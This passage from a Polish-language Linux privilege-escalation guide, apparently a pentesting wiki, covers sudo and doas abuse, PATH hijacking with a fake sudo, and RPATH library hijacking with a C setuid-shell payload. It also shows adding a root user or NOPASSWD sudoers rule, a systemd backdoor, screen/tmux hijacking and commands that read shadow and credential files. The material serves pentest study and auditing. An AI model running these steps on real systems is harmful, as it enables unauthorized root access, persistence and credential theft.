echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Istnieją alternatywy dla pliku binarnego `sudo`, takie jak `doas` w OpenBSD. Pamiętaj, aby sprawdzić jego konfigurację w pliku `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Jeśli `doas` zezwala na użycie edytora lub interpretera, sprawdź sposoby ucieczki w stylu GTFOBins:

```bash
doas vim
:!/bin/sh
```

Reguła `doas` umożliwiająca działanie jako root dla oryginalnego narzędzia `dstat` opartego na Pythonie wymaga również sprawdzenia ścieżki wtyczek. Jego [podręcznik](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) i [kod źródłowy](https://github.com/dstat-real/dstat/blob/master/dstat) wymieniają `/usr/share/dstat/` oraz `/usr/local/share/dstat/` jako lokalizacje wtyczek `dstat_*.py`. Jeśli bieżący użytkownik może zapisywać w lokalizacji faktycznie używanej przez zainstalowaną kompilację i przeszukiwać ją, wybrana wtyczka może zostać uruchomiona z tożsamością RunAs programu `doas`. Sprawdź efektywną regułę, sposób wyszukiwania wtyczek w tej kompilacji, uprawnienia do katalogu i katalogów nadrzędnych lub listy ACL oraz to, czy wywołujący może wybrać wtyczkę; sama reguła `dstat` lub katalog z prawem zapisu to tylko wskazówka. Inne implementacje `dstat` mogą korzystać z odmiennych systemów wtyczek. Sprawdź metadane pasywnie, nie ładując wtyczki.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Przejęcie sudo

Jeśli wiesz, że **użytkownik zwykle łączy się z maszyną i używa `sudo`** do eskalacji uprawnień, a uzyskałeś powłokę w kontekście tego użytkownika, możesz **utworzyć nowy plik wykonywalny sudo** , który uruchomi Twój kod jako root, a następnie polecenie użytkownika. Następnie **zmień zmienną $PATH** w kontekście użytkownika (na przykład dodając nową ścieżkę w pliku .bash_profile), aby przy uruchomieniu przez użytkownika polecenia sudo został uruchomiony Twój plik wykonywalny sudo.

Zauważ, że jeśli użytkownik korzysta z innej powłoki (nie bash), musisz zmodyfikować inne pliki, aby dodać nową ścieżkę. Na przykład [sudo-piggyback](https://github.com/APTy/sudo-piggyback) modyfikuje pliki `~/.bashrc`, `~/.zshrc` i `~/.bash_profile`. Inny przykład znajdziesz w [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Możesz też uruchomić coś w rodzaju:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Biblioteka współdzielona

### ld.so

Plik `/etc/ld.so.conf` wskazuje **lokalizację wczytywanych plików konfiguracyjnych**. Zazwyczaj plik ten zawiera następującą ścieżkę: `include /etc/ld.so.conf.d/*.conf`

Oznacza to, że zostaną odczytane pliki konfiguracyjne z `/etc/ld.so.conf.d/*.conf`. Te pliki konfiguracyjne **wskazują inne katalogi** , w których będą **wyszukiwane** **biblioteki** . Na przykład zawartość pliku `/etc/ld.so.conf.d/libc.conf` to `/usr/local/lib`. **Oznacza to, że system będzie szukać bibliotek w katalogu `/usr/local/lib`**.

Jeśli z jakiegoś powodu **użytkownik ma uprawnienia do zapisu** w którejkolwiek ze wskazanych ścieżek: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, dowolnym pliku w `/etc/ld.so.conf.d/` lub dowolnym katalogu wskazanym w pliku konfiguracyjnym w `/etc/ld.so.conf.d/*.conf`, może być w stanie eskalować uprawnienia.\
Na kolejnej stronie znajdziesz informacje **o tym, jak wykorzystać tę błędną konfigurację** :


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Po skopiowaniu biblioteki do `/var/tmp/flag15/` program użyje jej z tej lokalizacji, zgodnie ze zmienną `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Następnie utwórz złośliwą bibliotekę w `/var/tmp` za pomocą `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Możliwości

Możliwości Linuksa udostępniają procesowi **podzbiór dostępnych uprawnień roota**. To skutecznie dzieli **uprawnienia roota na mniejsze i odrębne jednostki**. Każdą z tych jednostek można następnie niezależnie przyznać procesom. W ten sposób zmniejsza się pełny zestaw uprawnień, ograniczając ryzyko ich wykorzystania.\
Przeczytaj poniższą stronę, aby **dowiedzieć się więcej o możliwościach i sposobach ich nadużywania**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Uprawnienia katalogów

W katalogu **bit „execute”** oznacza, że dany użytkownik może wykonać polecenie „**cd**”, aby przejść do folderu.\
Bit **„read”** oznacza, że użytkownik może **wyświetlać listę** **plików**, a bit **„write”** oznacza że użytkownik może **usuwać** i **tworzyć** nowe **pliki**.

## <span class="translation-source-anchor" id="acls"></span>ACL

Listy kontroli dostępu (ACL) stanowią dodatkową warstwę uznaniowych uprawnień, która może **zastępować tradycyjne uprawnienia ugo/rwx**. Uprawnienia te zapewniają większą kontrolę nad dostępem do plików i katalogów, umożliwiając przyznawanie lub odmawianie praw konkretnym użytkownikom, którzy nie są ich właścicielami ani nie należą do odpowiedniej grupy. Ten poziom **szczegółowości pozwala precyzyjniej zarządzać dostępem**. Więcej informacji znajdziesz [**tutaj**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Przyznaj** użytkownikowi „kali” uprawnienia do odczytu i zapisu pliku:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Znajdź** w systemie pliki z określonymi ACL:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Ukryte tylne wejście ACL w plikach dołączanych do sudoers

Częstą błędną konfiguracją jest należący do roota plik w `/etc/sudoers.d/` z trybem `440`, który mimo to zapewnia użytkownikowi o niskich uprawnieniach dostęp do zapisu za pośrednictwem ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Jeśli widzisz wpis w rodzaju `user:alice:rw-`, użytkownik może dopisać regułę sudo mimo restrykcyjnych bitów trybu:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

To ścieżka do utrwalenia dostępu i eskalacji uprawnień o poważnych konsekwencjach, ponieważ łatwo ją przeoczyć podczas przeglądu ograniczonego do `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Otwarte sesje powłoki

Dostęp do GNU Screen między użytkownikami zależy od **konfiguracji i ACL uruchomionej sesji**, a nie tylko od wersji programu. [Dokumentacja GNU Screen](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) podaje, że program musi być skompilowany z obsługą wielu użytkowników; ustawienia `multiuser on` oraz przyznanie dostępu za pomocą `acladd` lub odpowiedniego `aclchg` umożliwiają innemu użytkownikowi dołączenie do sesji. [Podręcznik wymaga również bitu setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) do wyszukiwania sesji między użytkownikami. Widoczny gniazdo należące do roota lub plik binarny `screen` z ustawionym bitem SUID same w sobie nie potwierdzają, że można dołączyć do powłoki roota. Zanim uznasz to za ścieżkę eskalacji uprawnień, sprawdź, czy aktywna sesja obsługuje wielu użytkowników, czy bieżący użytkownik ma efektywne uprawnienia do wprowadzania danych i wykonywania poleceń oraz czy powłoka w tej sesji działa z uprawnieniami uprzywilejowanego właściciela.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>przejęcie sesji screen

**Wyświetlanie sesji screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Przejęcie sesji screen — lokalizacje gniazd (niektóre systemy udostępniają jedno jako dowiązanie symboliczne do drugiego): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Dołączanie do sesji**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>przejęcie sesji tmux

Był to problem **starszych wersji tmux**. Nie udało mi się przejąć sesji tmux (v2.1) utworzonej przez roota jako użytkownik bez uprawnień.

**Wyświetlanie sesji tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Lokalizacje gniazd (niektóre systemy udostępniają jedno jako dowiązanie symboliczne do drugiego) — przejęcie sesji tmux: tmux -S /tmp/dev sess ls Aby wyświetlić sesje przy użyciu tego gniazda, możesz uruchomić sesję tmux na tym gnieździe...](<../../images/image (837).png>)

**Dołączanie do sesji**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Sprawdź **maszynę Valentine z HTB** , aby zobaczyć przykład.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Przewidywalny PRNG w Debian OpenSSL — CVE-2008-0166

Klucze wygenerowane przy użyciu podatnych kompilacji OpenSSL w Debianie lub jego pochodnych w historycznym okresie podatności mogą mieć przewidywalną losowość; obecna dystrybucja hosta ani załatana wersja OpenSSL nie pozwalają ustalić, w jaki sposób wygenerowano starszy klucz. Sprawdź **konkretny klucz** w odpowiedniej historycznej czarnej liście i zweryfikuj jego pochodzenie. Podręcznik [`ssh-vulnkey`](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) Debiana opisuje sprawdzanie kluczy publicznych i plików `authorized_keys`, a [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) dokumentuje poprawkę OpenSSL. Wpis w pliku `authorized_keys` konta uprzywilejowanego może wskazywać drogę do eskalacji uprawnień tylko wtedy, gdy można odzyskać odpowiadający mu klucz prywatny, a obowiązujące zasady SSH nadal akceptują ten klucz dla tego konta; słaby klucz **hosta** sam w sobie nie jest poświadczeniem umożliwiającym logowanie. Wymień przejęte klucze i usuń stare autoryzacje.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Ważne wartości konfiguracji SSH

- **PasswordAuthentication:** Określa, czy dozwolone jest uwierzytelnianie hasłem. Domyślnie w upstream OpenSSH ustawiona jest wartość `yes`; konfiguracja dystrybucji może ją nadpisać.
- **PubkeyAuthentication:** Określa, czy dozwolone jest uwierzytelnianie kluczem publicznym. Domyślna wartość to `yes`.
- **PermitEmptyPasswords**: Gdy uwierzytelnianie hasłem jest dozwolone, określa, czy serwer zezwala na logowanie na konta z pustym hasłem. Domyślna wartość to `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Pliki kontrolujące logowanie

Pliki te wpływają na to, kto może się logować i w jaki sposób:

- **`/etc/nologin`**: jeśli plik istnieje, blokuje logowanie użytkownikom innym niż root i wyświetla jego treść.
- **`/etc/securetty`**: ogranicza miejsca, z których root może się logować (lista dozwolonych TTY).
- **`/etc/motd`**: baner wyświetlany po zalogowaniu (może ujawniać informacje o środowisku lub konserwacji).

### <span class="translation-source-anchor" id="permitrootlogin"></span>Zezwalaj na logowanie jako root

Określa, czy root może logować się za pomocą SSH. Domyślną wartością w upstreamie OpenSSH jest `prohibit-password`; konfiguracja dystrybucji może ją zmienić. Możliwe wartości:

- `yes`: root może logować się za pomocą hasła i klucza prywatnego
- `without-password` lub `prohibit-password`: root może logować się wyłącznie za pomocą klucza prywatnego
- `forced-commands-only`: root może logować się wyłącznie za pomocą klucza prywatnego i tylko wtedy, gdy określono opcje poleceń
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Zaufane urzędy certyfikacji certyfikatów użytkowników SSH

`TrustedUserCAKeys` wskazuje klucze publiczne, którym sshd ufa przy podpisywaniu certyfikatów **użytkowników** . Jeśli odpowiadający im prywatny klucz CA jest dostępny do odczytu dla użytkownika o niższych uprawnieniach, sprawdź, kto może uzyskać certyfikat i jako które podmioty konta można go uwierzytelnić. `AuthorizedPrincipalsFile` lub `AuthorizedPrincipalsCommand` mogą ograniczać akceptowane nazwy; jeśli nie skonfigurowano żadnej z tych opcji, certyfikat musi zawierać nazwę docelowego konta. `PermitRootLogin prohibit-password` blokuje uwierzytelnianie roota hasłem, ale nadal może zezwalać na uwierzytelnianie certyfikatem. Sama ujawniona ścieżka do klucza nie dowodzi, że dostęp jest możliwy: sprawdź parę kluczy publiczny/prywatny, efektywne reguły `Match`, zasady dotyczące konta, hasło do klucza, unieważnienie oraz akceptowane algorytmy podpisu. Nie umieszczaj bajtów klucza prywatnego w wynikach enumeracji. Zobacz [podręcznik konfiguracji serwera OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Prywatny klucz CA może być również używany **bez możliwości odczytu** przez bieżącego użytkownika, jeśli reguła delegowania uprawnień pozwala mu uruchomić nieograniczony [program do podpisywania certyfikatów, taki jak `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) w kontekście tożsamości właściciela klucza. Powiąż dokładne dozwolone polecenie i argumenty z dostępem konta podpisującego do klucza, publicznym CA zaufanym według efektywnej konfiguracji sshd, podmiotem akceptowanym dla docelowego konta, okresem ważności certyfikatu oraz zasadami logowania tego konta. Samo delegowane polecenie podpisujące lub plik z zaufanym CA nie dowodzą dostępu do innego konta; podczas pasywnej enumeracji nie podpisuj testowego certyfikatu.

Informacje o odrębnej ścieżce zaufania do CA dla poszczególnych kont znajdziesz w artykule [Niejednoznaczność separatora podmiotu w certyfikacie SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>Plik autoryzowanych kluczy

Określa pliki zawierające klucze publiczne, których można używać do uwierzytelniania użytkowników. Może zawierać tokeny takie jak `%h`, które zostaną zastąpione katalogiem domowym. **Można podać ścieżki bezwzględne** (zaczynające się od `/`) lub **ścieżki względne względem katalogu domowego użytkownika**. Na przykład:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Ta konfiguracja oznacza, że jeśli spróbujesz zalogować się za pomocą klucza **prywatnego** użytkownika „**testusername**”, ssh porówna klucz publiczny z Twojego klucza z kluczami w plikach `/home/testusername/.ssh/authorized_keys` i `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Przekazywanie agenta SSH pozwala **używać lokalnych kluczy SSH zamiast pozostawiać klucze** (bez haseł!) na serwerze. Dzięki temu można **przeskoczyć** przez SSH **na jeden host** , a stamtąd **przejść na kolejny** host **używając** **klucza** znajdującego się na **hoście początkowym**.

Tę opcję należy ustawić w pliku `$HOME/.ssh.config` w następujący sposób:

```
Host example.com
  ForwardAgent yes
```

Zwróć uwagę, że jeśli `Host` ma wartość `*`, za każdym razem, gdy użytkownik przełącza się na inną maszynę, ten host będzie mógł uzyskać dostęp do kluczy (co stanowi problem związany z bezpieczeństwem).

Plik `/etc/ssh_config` może **zastąpić** tę **opcję** i zezwolić na tę konfigurację lub jej zabronić.\
Plik `/etc/sshd_config` może **zezwolić** na przekazywanie ssh-agent lub go **zabronić** za pomocą słowa kluczowego `AllowAgentForwarding` (domyślnie jest dozwolone).

Jeśli okaże się, że w danym środowisku skonfigurowano przekazywanie agenta, zapoznaj się z poniższą stroną, ponieważ **możesz wykorzystać tę funkcję do eskalacji uprawnień**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Interesujące pliki

### <span class="translation-source-anchor" id="profiles-files"></span>Pliki profili

Plik `/etc/profile` oraz pliki w katalogu `/etc/profile.d/` to **skrypty uruchamiane po otwarciu przez użytkownika nowej powłoki**. Dlatego jeśli możesz **zapisywać w nich lub je modyfikować, możesz eskalować uprawnienia**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Jeśli znajdziesz nietypowy skrypt profilu, sprawdź, czy nie zawiera **wrażliwych informacji**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Pliki passwd/shadow

W zależności od systemu operacyjnego pliki `/etc/passwd` i `/etc/shadow` mogą mieć inne nazwy lub mogą istnieć ich kopie zapasowe. Dlatego zaleca się **odnaleźć je wszystkie** i **sprawdzić, czy można je odczytać** , aby ustalić, **czy zawierają skróty** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Czasami w pliku `/etc/passwd` (lub jego odpowiedniku) można znaleźć **skróty haseł** .

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Zapisywalny plik /etc/passwd

Najpierw wygeneruj hasło za pomocą jednego z poniższych poleceń.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Następnie dodaj użytkownika `hacker` i ustaw wygenerowane hasło.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Np.: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Możesz teraz użyć polecenia `su`, podając `hacker:hacker`

Możesz też użyć poniższych wierszy, aby dodać użytkownika testowego bez hasła.\
OSTRZEŻENIE: może to obniżyć obecny poziom bezpieczeństwa maszyny.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

UWAGA: W systemach BSD plik `/etc/passwd` znajduje się w plikach `/etc/pwd.db` i `/etc/master.passwd`, a plik `/etc/shadow` nosi nazwę `/etc/spwd.db`.

Sprawdź, czy możesz **zapisywać w niektórych wrażliwych plikach**. Na przykład, czy możesz zapisywać w jakimś **pliku konfiguracji usługi**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Na przykład, jeśli na maszynie działa serwer **Tomcat** i możesz **zmodyfikować plik konfiguracji usługi Tomcat w katalogu /etc/systemd/** , możesz zmienić wiersze:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Twoje tylne wejście zostanie uruchomione przy następnym uruchomieniu Tomcata.

### <span class="translation-source-anchor" id="check-folders"></span>Sprawdź katalogi

Następujące katalogi mogą zawierać kopie zapasowe lub interesujące informacje: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Prawdopodobnie nie uda Ci się odczytać ostatniego, ale spróbuj).

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Nietypowe lokalizacje/pliki należące do użytkownika

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Zmodyfikowane pliki z ostatnich min

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Pliki bazy danych SQLite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

W przypadku czytelnych baz danych aplikacji sprawdź nazwy tabel i kolumn pod kątem nazw użytkowników i skrótów haseł. Znalezienie skrótu, odzyskanie hasła i potwierdzenie jego ponownego użycia na koncie lokalnym to odrębne kroki; ogólny ciąg 32 znaków szesnastkowych nie wystarcza, by wnioskować, że jest to MD5 lub że umożliwia dostęp do konta.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_pliki history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Jeśli czytelna historia powłoki zawiera polecenie `sudo`, po którym następuje krótki wiersz przypominający hasło, ręcznie sprawdź sąsiednie wiersze. Hasło wpisane w zwykłym monicie `sudo` nie jest zapisywane w historii powłoki; kolejny wiersz to jedynie możliwe przypadkowe dane wejściowe powłoki, a nie dowód, że hasło jest poprawne. Znacznik `.sudo_as_admin_successful` świadczy o wcześniejszym użyciu, a nie o aktualnych uprawnieniach.

### <span class="translation-source-anchor" id="hidden-files"></span>Ukryte pliki

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Skrypty/pliki binarne w PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Pliki WWW**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Kopie zapasowe**

Sprawdź czytelne pliki w katalogach kopii zapasowych, a także pliki, których **nazwy** zawierają `backup`: archiwum o nieopisowej nazwie lub z rozszerzeniem wskazującym na szyfrowanie nadal może ujawniać stare dane aplikacji. Zaszyfrowane archiwum jest jedynie potencjalnym źródłem wycieku. Odzyskanie hasła, sprawdzenie jego zawartości, odzyskanie skrótu hasła aplikacji oraz potwierdzenie ponownego użycia tego hasła na koncie Unix to odrębne kwestie wymagające weryfikacji; skrót w archiwum nie dowodzi, że możliwe jest lokalne logowanie.

Czytelne kopie zapasowe maszyn wirtualnych również należy sprawdzić. Konfiguracja VirtualBox `.vbox` może wskazywać dołączone obrazy `.vdi` i zawierać metadane zaszyfrowanego klucza dysku; [VirtualBox opisuje, że zaszyfrowany klucz danych jest przechowywany w konfiguracji maszyny wirtualnej](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Zarówno konfiguracja, jak i obraz muszą być dostępne, aby można było przeprowadzić analizę dysku w trybie offline. Wolumin gościa może mieć własną [warstwę szyfrowania LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), która wymaga osobnego klucza. Nawet po autoryzowanym odszyfrowaniu stare skrypty lub konfiguracja mogą zawierać hasło; przed uznaniem tego za lokalną eskalację uprawnień ustal, czy dane poświadczenie jest aktualne dla konta na hoście oraz czy obowiązująca polityka `sudo` pozwala wykonać uprzywilejowane polecenie. Podczas pasywnej enumeracji zinwentaryzuj ścieżki i uprawnienia, nie kopiując, nie odszyfrowując ani nie montując obrazów.

Podczas sprawdzania czytelnego archiwum najpierw wyświetl nazwy jego elementów, zanim cokolwiek rozpakujesz: mogą się w nim znajdować ukryte pliki uwierzytelniające, kody odzyskiwania lub klucze SSH, nawet jeśli ich aktywne kopie są chronione. Nazwy plików są jedynie wskazówką; osobno zweryfikuj zawartość oraz ewentualne ponowne użycie danych konta.

Priorytetowo sprawdź **czytelne archiwa należące do innego użytkownika** w katalogach kopii zapasowych, zwłaszcza archiwa należące do roota i dostępne dzięki członkostwu w grupie. Stare archiwum może zawierać konfigurację lub sekret uwierzytelniający, nawet jeśli aktywna kopia jest chroniona. W przypadku lokalnego interfejsu użytkownika kopii zapasowych, takiego jak [Backrest](https://garethgeorge.github.io/backrest/), sprawdź efektywne konto usługi oraz to, czy użytkownik o niższych uprawnieniach może odczytać jej konfigurację lub uwierzytelnić się w interfejsie. Jej [skrypty hook](https://garethgeorge.github.io/backrest/docs/hooks) i [interfejs poleceń restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) mogą działać z uprawnieniami demona do plików i poleceń; samo nasłuchiwanie na interfejsie loopback nie przesądza o skutkach. `passwordBcrypt` Backrest to zakodowany w base64 hash bcrypt w jego [kodzie uwierzytelniania](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), a nie hasło w postaci jawnej. Zanim uznasz ujawnione archiwum lub interfejs użytkownika za granicę uprawnień, potwierdź tożsamość usługi, dostępność prawidłowych poświadczeń oraz dostęp do odpowiedniego planu lub repozytorium.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Znane pliki zawierające hasła

Przeczytaj kod [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS) — wyszukuje on **różne potencjalne pliki mogące zawierać hasła**.\
**Innym interesującym narzędziem** , którego możesz do tego użyć, jest [**LaZagne**](https://github.com/AlessandroZ/LaZagne) — aplikacja open source służąca do odzyskiwania wielu haseł przechowywanych na lokalnym komputerze z systemem Windows, Linux lub Mac.

Jeśli plik `/etc/guacamole/guacamole.properties` jest dostępny do odczytu, sprawdź ustawienia połączenia z bazą danych `mysql-*`, `postgresql-*` lub `sqlserver-*`. Jeśli konto ma uprawnienia do odczytu tabel JDBC Guacamole, `guacamole_connection_parameter` może zawierać zapisane wartości SSH: `username`, `password`, `private-key` lub `passphrase`. Zacznij od identyfikatorów połączeń i nazw parametrów, a następnie sprawdź tylko odpowiednie wiersze; zapisana wartość może być tokenem dynamicznym lub odwołaniem do skarbca, a nie sekretem nadającym się do ponownego użycia. Zobacz [schemat JDBC Guacamole](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) i [parametry połączenia SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

[Menedżer haseł pswm](https://github.com/Julynx/pswm#usage) domyślnie przechowuje zaszyfrowany skarbiec w `~/.local/share/pswm/pswm`. Jeśli skarbiec innego użytkownika jest widoczny, sprawdź, do kogo należy i czy Twoje konto rzeczywiście może go odczytać. Sama ścieżka do skarbca nie ujawnia poświadczeń; odzyskanie hasła głównego, znalezienie hasła do konta nadającego się do ponownego użycia oraz potwierdzenie uprawnień tego konta to odrębne kroki.

